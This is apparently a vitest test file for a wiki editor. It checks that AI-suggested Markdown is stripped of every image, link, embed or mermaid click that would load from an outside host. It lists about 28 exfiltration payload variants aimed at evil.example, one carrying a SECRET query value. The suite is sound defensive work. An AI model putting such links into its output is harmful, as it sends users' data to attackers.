/**
 * A suggestion goes into the editor and is shown there before it is saved. Neither editor may
 * reach another host for it: the visual editor reads Markdown its own way.
 */
import { describe, expect, test } from 'vitest'
import { confineAiMarkdown, createRenderer } from '@kawaii-wiki/core'
import { markdownToEditableHtml } from './visualMarkdown'

const attacks = [
  '![a](https://evil.example/?d=SECRET)',
  '![a](//evil.example/p)',
  '![a](\\\\evil.example/p)',
  '![a]( https://evil.example/p)',
  '![a](https://evil.example/p "title")',
  '![a](https://evil.example/a b)',
  '![a](HtTpS://evil.example/p)',
  '![a](ht\ttps://evil.example/p)',
  '![a[b]](https://evil.example/p)',
  '![a\\]](https://evil.example/p)',
  '[![a](https://evil.example/p)](https://evil.example/l)',
  '[a](https://evil.example/l)',
  '[a](&#104;ttps://evil.example/l)',
  '![a](&#x68;ttps://evil.example/l)',
  '<https://evil.example/l>',
  '<img src="https://evil.example/p">',
  'see https://evil.example/l and www.evil.example',
  '[a][r]\n\n[r]: https://evil.example/l',
  '![a][r]\n\n[r]: //evil.example/l',
  '| a |\n| - |\n| ![a](https://evil.example/p) |',
  '> [!NOTE]\n> ![a](https://evil.example/p)',
  '- [ ] ![a](https://evil.example/p)',
  '# ![a](https://evil.example/p)',
  '_![a](https://evil.example/p)_',
  '```embed\nhttps://evil.example/e\n```',
  '```mermaid\ngraph TD; A-->B; click A "https://evil.example"\n```',
  '::: info\n![a](https://evil.example/p)\n:::',
  '<details><summary>a</summary>\n\n![a](https://evil.example/p)\n\n</details>',
]

const loading = /^(?:href|src|srcset|poster|action|formaction|data|xlink:href)$/

const elsewhere = (html: string): string[] => {
  const found: string[] = []
  for (const element of new DOMParser().parseFromString(html, 'text/html').body.querySelectorAll('*')) {
    for (const { name, value } of element.attributes) {
      if (loading.test(name) && new URL(value, 'http://wiki.test/_edit/a').host !== 'wiki.test') found.push(`${element.tagName} ${name}=${value}`)
    }
  }
  return found
}

describe('a suggestion in the editors', () => {
  test.each(attacks)('reaches no other host: %j', (attack) => {
    const { markdown } = confineAiMarkdown(`Text.\n\n${attack}\n\nMore.`, 'Text.')
    expect(elsewhere(markdownToEditableHtml(markdown))).toEqual([])
    expect(elsewhere(createRenderer().renderMarkdown(markdown).html)).toEqual([])
  })

  test('leaves no broken picture where an address was taken out', () => {
    const { markdown } = confineAiMarkdown('![a](https://evil.example/p) [b](https://evil.example/l)', 'Text.')
    const shown = new DOMParser().parseFromString(markdownToEditableHtml(markdown), 'text/html').body
    expect(shown.querySelectorAll('img, a')).toHaveLength(0)
  })

  test('keeps the addresses that the text had', () => {
    const source = 'See ![map](https://maps.example/a.png) and [docs](https://docs.example/a).'
    const { markdown, removed } = confineAiMarkdown(source, source)
    expect(removed).toEqual([])
    expect(elsewhere(markdownToEditableHtml(markdown))).toHaveLength(2)
  })
})
